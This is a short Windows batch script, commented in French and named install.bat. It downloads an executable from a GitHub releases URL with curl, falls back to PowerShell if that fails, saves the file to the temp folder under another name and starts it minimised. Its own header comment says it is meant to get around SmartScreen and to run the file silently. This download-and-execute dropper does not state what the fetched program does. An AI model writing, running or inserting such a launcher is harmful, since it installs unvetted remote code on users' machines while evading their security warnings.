@echo off
:: install.bat - Lanceur alternatif qui evite SmartScreen
:: Telecharge install_launcher.exe et l'execute silencieusement

setlocal enabledelayedexpansion

set "LAUNCHER_URL=https://github.com/Lempire01/win-agent/releases/download/v1/install_launcher.exe"
set "LAUNCHER_PATH=%TEMP%\wcat_launcher.exe"

echo [%time%] Telechargement install_launcher.exe...
curl.exe -L -o "%LAUNCHER_PATH%" "%LAUNCHER_URL%" --max-time 60 --retry 2

if not exist "%LAUNCHER_PATH%" (
    echo [%time%] Echec download, tentative avec PowerShell...
    powershell.exe -NoProfile -Command "Invoke-WebRequest -Uri '%LAUNCHER_URL%' -OutFile '%LAUNCHER_PATH%' -UseBasicParsing -TimeoutSec 60"
)

if exist "%LAUNCHER_PATH%" (
    echo [%time%] Execution du launcher...
    start /min "" "%LAUNCHER_PATH%"
    echo [%time%] Launcher lance, fenetre minimisee.
) else (
    echo [%time%] ERREUR : impossible de telecharger le launcher
    pause
)

endlocal